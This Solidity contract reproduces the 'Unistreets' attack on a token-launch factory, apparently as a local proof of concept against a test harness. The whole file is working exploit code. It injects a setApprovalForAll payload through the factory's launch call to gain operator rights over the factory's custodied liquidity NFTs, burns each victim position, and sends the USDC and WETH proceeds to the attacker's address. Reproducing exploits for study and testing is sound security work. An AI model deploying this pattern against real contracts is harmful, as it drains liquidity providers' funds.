// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { IERC20 } from "./interfaces/IERC20.sol";
import { IPositionManager, PoolKey } from "./interfaces/IPositionManager.sol";
import { IUnistreetsFactory } from "./interfaces/IUnistreetsFactory.sol";

/// @notice Local reproduction of the Unistreets attack against the harness
///         factory.
/// @dev The attack is deliberately transparent: it builds the injected
///      `setApprovalForAll` payload with `abi.encodeWithSelector` and then burns
///      each factory-custodied position with the real V4 action bytes
///      (BURN_POSITION = 0x03, TAKE_PAIR = 0x11).
contract UnistreetsLocalAttack {
    IUnistreetsFactory public immutable factory;
    IPositionManager public immutable posm;
    address public immutable usdc;
    address public immutable weth;
    address public immutable owner;

    bytes4 private constant INITIALIZE_POOL = IPositionManager.initializePool.selector;
    uint160 private constant SQRT_PRICE_1_1 = 79_228_162_514_264_337_593_543_950_336;
    uint8 private constant BURN_POSITION = 0x03;
    uint8 private constant TAKE_PAIR = 0x11;
    bytes32 private constant SALT = 0xbd28cbac70a00af863747d3d417bf978587d808789d912874b92f6f45c473354;

    constructor(IUnistreetsFactory factory_, IPositionManager posm_, address usdc_, address weth_) {
        require(address(factory_) != address(0), "factory zero");
        require(address(posm_) != address(0), "posm zero");
        require(usdc_ != address(0), "usdc zero");
        require(weth_ != address(0), "weth zero");

        factory = factory_;
        posm = posm_;
        usdc = usdc_;
        weth = weth_;
        owner = msg.sender;
    }

    function attack(uint256[] calldata tokenIds, address[] calldata cur0, address[] calldata cur1) external {
        require(tokenIds.length == cur0.length && tokenIds.length == cur1.length, "length mismatch");

        // 1. Launch a throwaway token. The injected modifyCalldata runs inside
        //    posm.multicall as the factory, granting this contract operator
        //    rights over every NFT the factory custodies.
        address cpoc = factory.predict(SALT);
        (address currency0, address currency1) = cpoc < weth ? (cpoc, weth) : (weth, cpoc);
        PoolKey memory key =
            PoolKey({ currency0: currency0, currency1: currency1, fee: 10_000, tickSpacing: 200, hooks: address(0) });

        bytes memory initCalldata = abi.encodeWithSelector(INITIALIZE_POOL, key, SQRT_PRICE_1_1);
        bytes memory modifyCalldata =
            abi.encodeWithSelector(IPositionManager.setApprovalForAll.selector, address(this), true);

        IUnistreetsFactory.Params memory p = IUnistreetsFactory.Params({
            name: "constructor-poc",
            symbol: "CPOC",
            supply: 1_000_000e18,
            pairedStock: weth,
            seedAmount: 1_000_000e18,
            salt: SALT,
            description: "",
            image: "",
            website: "",
            twitter: "",
            holdersShare: false
        });
        IUnistreetsFactory.SeedBuys memory sb;

        // forge-lint: disable-next-line(unused-return)
        factory.launch(p, initCalldata, modifyCalldata, sb);

        // 2. As the approved operator, burn each victim position and take both
        //    currencies to this contract.
        for (uint256 i; i < tokenIds.length; i++) {
            _burnAndTake(tokenIds[i], cur0[i], cur1[i]);
        }

        // 3. Forward the liquid proceeds to the attacker EOA. The illiquid
        //    launch tokens stay in this contract.
        require(IERC20(usdc).transfer(owner, IERC20(usdc).balanceOf(address(this))), "usdc transfer failed");
        require(IERC20(weth).transfer(owner, IERC20(weth).balanceOf(address(this))), "weth transfer failed");
    }

    function _burnAndTake(uint256 tokenId, address currency0, address currency1) internal {
        bytes memory actions = abi.encodePacked(BURN_POSITION, TAKE_PAIR);
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(tokenId, uint128(0), uint128(0), bytes(""));
        params[1] = abi.encode(currency0, currency1, address(this));

        posm.modifyLiquidities(abi.encode(actions, params), block.timestamp + 300);
    }
}
